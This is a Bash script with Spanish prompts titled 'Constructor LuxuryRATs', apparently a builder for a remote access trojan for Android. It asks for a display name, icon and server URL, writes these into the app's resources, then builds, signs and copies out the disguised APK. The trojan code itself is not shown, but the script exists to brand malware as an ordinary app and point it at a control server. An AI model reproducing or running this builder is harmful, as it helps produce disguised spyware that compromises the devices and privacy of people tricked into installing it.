#!/bin/bash
set -e
cd "$(dirname "$0")"
echo "=== Constructor LuxuryRATs ==="
read -rp "Nombre visible de la app: " NAME
[ -z "$NAME" ] && { echo "Nombre obligatorio"; exit 1; }
read -rp "Ruta del icono PNG (Enter = por defecto): " ICON
read -rp "URL del servidor: " URL
[ -z "$URL" ] && { echo "URL obligatoria"; exit 1; }
SLUG=$(echo "$NAME" | tr ' ' '_' | tr -cd 'A-Za-z0-9_')
VER=$(date +%s | cut -c1-9)
echo "[i] Nombre: $NAME"
echo "[i] Salida: dist/$SLUG.apk"
if [ -n "$ICON" ] && [ -f "$ICON" ]; then
  for d in hdpi:72 xhdpi:96 xxhdpi:144 xxxhdpi:192; do
    D=${d%%:*}; S=${d##*:}
    convert "$ICON" -resize ${S}x${S} app/src/main/res/mipmap-$D/ic_launcher.png
  done
  echo "[+] Icono aplicado"
else
  echo "[i] Icono por defecto"
fi
sed -i "s|<string name=\"app_name\">.*</string>|<string name=\"app_name\">$NAME</string>|" app/src/main/res/values/strings.xml
sed -i "s|<string name=\"server_url\">.*</string>|<string name=\"server_url\">$URL</string>|" app/src/main/res/values/strings.xml
sed -i "s|versionCode [0-9]*|versionCode $VER|" app/build.gradle
gradle :app:assembleDebug --no-daemon -q
mkdir -p dist
cp app/build/outputs/apk/debug/app-debug.apk /tmp/raw.apk
zipalign -p -f 4 /tmp/raw.apk /tmp/al.apk
apksigner sign --ks ~/.android/debug.keystore --ks-key-alias androiddebugkey \
  --ks-pass pass:android --key-pass pass:android --out "dist/$SLUG.apk" /tmp/al.apk
cp "dist/$SLUG.apk" /mnt/c/Users/USUARIO/Downloads/
echo "[OK] dist/$SLUG.apk  y copiado a Descargas"
